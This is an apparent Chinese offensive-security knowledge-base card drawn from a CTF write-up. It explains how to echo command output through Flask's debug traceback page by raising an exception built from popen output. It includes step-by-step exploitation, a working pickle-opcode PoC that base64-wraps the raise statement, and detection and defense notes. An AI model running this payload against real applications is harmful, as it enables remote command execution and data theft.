---
id: web-python-framework-flask-debug-exception-traceback-command-echo
title: Flask debug 模式无回显取数：raise Exception(popen(cmd).read()) 让命令输出进 Werkzeug 调试 traceback
type: scenario
domain: web
path: web/python/framework
technique: flask-debug-exception-traceback-command-echo
tags:
- python
- flask
- debug
- traceback
- no-egress
- command-echo
- pickle
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V870
  verified_at: '2026-11-16T18:32:09+08:00'
  notes: '已对照原文与图01核对：debug=True 下 raise Exception(popen(cmd).read()) 经 Werkzeug 调试页回显 Exception: longlonepc\longlone；eval 不能执行 raise，需 exec/base64 包裹；受限 unpickler 链路（config.notadmin→config.backdoor）与原文一致。已修正 backdoor 参数为单个字符串（原文 pickle S''...''）。未验证点：原文无 Flask 版本，属 CTF 环境。'
url: /docs/web/python/framework/web-python-framework-flask-debug-exception-traceback-command-echo/
draft: false
kb_aliases:
- Flask 不出网回显
- debug 报错回显命令输出
- raise Exception popen whoami
- Werkzeug traceback 回显
- eval 调 exec 抛异常
- Flask 无回显取数
---

## 一句话结论

目标不出网、拿到的只是 `eval` 且 HTTP 响应没有命令输出时，如果 Flask 开了 `debug=True`，可以把命令输出塞进异常消息：`raise Exception(__import__('os').popen('whoami').read())`，Werkzeug 调试错误页会渲染 traceback 和异常值，命令结果直接出现在响应里；由于 `eval` 不能执行 `raise` 语句，需要用 `eval("exec(...)")` 或等价的 `exec(base64.b64decode(...))` 承载。

## 原理

- **Flask debug 的错误页**：`debug=True` 时未捕获异常交给 Werkzeug debugger，返回带 traceback、异常类型和异常 `str()` 的 HTML 调试页（非 debug 下只有通用 500 页）。异常消息因此成为一个可控的「输出通道」。
- **为什么用异常而不是 print**：`print`/`os.system` 的输出落在服务端 stdout 或子进程控制台，HTTP 响应里看不到；而 `Exception(<命令输出>)` 的异常值会在调试页中显示，属于「服务端 → 响应」的同步回显。
- **eval 的限制**：`eval` 只接受表达式，不能直接写 `raise ...` 语句；攻击链通常用 `eval("exec(<code>)")`，或在 pickle `__reduce__`/受限 unpickler 的回调里调用一个 `exec(s)`/`eval(s)` 的封装函数，让 `exec` 执行含 `raise` 的代码。
- **原文链路**：题目用 `RestrictedUnpickler` 只允许 `config.notadmin` 与 `config.backdoor`；反序列化先把 `notadmin['admin']` 置 `yes`，再调用 `backdoor` 执行 `eval('exec(__import__("base64").b64decode(b"..."))')`，base64 解出的就是 `raise Exception(__import__('os').popen('whoami').read())`，调试页回显 `Exception: longlonepc\longlone`。
- **适用边界**：只在 debug 模式有效；命令输出过长/含特殊字符时异常页可能截断或转义；如果目标把 debugger 的 PIN 关闭/替换为通用错误页则不成立，需要换其它回显通道。

## 触发条件

- Flask 应用 `debug=True`（开发/比赛环境常见），且未捕获的异常会返回 Werkzeug 调试页。
- 已有任意 Python 代码执行原语（pickle 反序列化、SSTI、eval 注入等），且能执行 `exec`/语句级代码（纯 `eval` 需包裹 `exec`）。
- 目标不出网或反弹 shell 不可用；攻击者能看到 HTTP 错误响应。

## 利用步骤

1. 准备要在目标执行的代码：`raise Exception(__import__('os').popen('whoami').read())`。
2. 如果原语是 `eval`，构造成 `exec(base64.b64decode('<payload_b64>'))` 再交给 `eval` 执行。
3. 原文通过受限 pickle 构造：设置 `config.notadmin['admin']='yes'` 后调用 `config.backdoor('exec(__import__("base64").b64decode(b"..."))')`（pickle 中以 `S'...'` 传单个字符串，`backdoor` 里 `''.join(cmd)` 对字符串即原样返回），`backdoor` 内部 `eval` 执行 `exec(...)`。
4. 发送请求触发反序列化；异常抛出后 Werkzeug 调试页显示 `Exception: <命令输出>`。
5. 换 `whoami`/`id`/`cat /flag` 等命令重复获取数据。

## PoC

原文 exp 的关键部分：

```python
from base64 import b64encode
from urllib.parse import quote

exc = "raise Exception(__import__('os').popen('whoami').read())"
exc = b64encode(exc.encode())

opcode = b'''cconfig
notadmin
(S'admin'
S'yes'
u0(cconfig
backdoor
(S'exec(__import__("base64").b64decode(b"%s"))'
lo.''' % (exc)

print(quote(b64encode(opcode).decode()))
```

请求 `/?name=<上述 urlencode 的 base64 pickle>`，调试页回显：

```
Exception: longlonepc\longlone
```

（`Exception` 后的内容即 `whoami` 输出。）

## 变体与关联

- 非 debug 模式没有调试页，可用内存马开回显路由：`sys.modules['__main__'].__dict__['app']` 取运行中 app 后 `add_url_rule`（见本批另一张卡 `web-python-framework-flask-main-module-app-add-url-route-echo`）。
- 其它无回显取数通道：把命令输出写进自身源码再 GET（SSTI 卡 `web-python-ssti-jinja2-noecho-flag-write-into-source`）、布尔/时间盲注、DNS/HTTP 外带（目标不出网时不可用）、异常/日志注入。
- 若 debug 页存在但 PIN 未解锁，只能看到 traceback/异常值而不能进交互控制台；`raise Exception` 回显不依赖 PIN。

## 检测与防御

- 生产环境关闭 `debug`，统一 500 错误页，禁止 Werkzeug debugger 对外暴露。
- 检测：响应中出现 `Exception: <系统命令输出>`/Werkzeug traceback；请求参数带 base64 pickle、`__reduce__`、`exec(`/`popen(` 特征；debug 页被异常频繁触发。
- 防御：反序列化使用白名单且不 `eval`；禁用 `os.popen` 等危险调用；对调试页做访问控制。

## 参考验证要点

- 原文图 01：调试页显示 `Exception: longlonepc\longlone`，即 `whoami` 输出。
- 原文 exp 中 `RestrictedUnpickler` 仅允许 `config.notadmin`/`config.backdoor`，`backdoor` 内 `eval(''.join(cmd))`；base64 层负责把 `raise` 语句交给 `exec`。
- 原文为 CTF 场景，无 CVE/版本；文中 Flask 环境未见明确版本号，卡内未填 affected_versions。
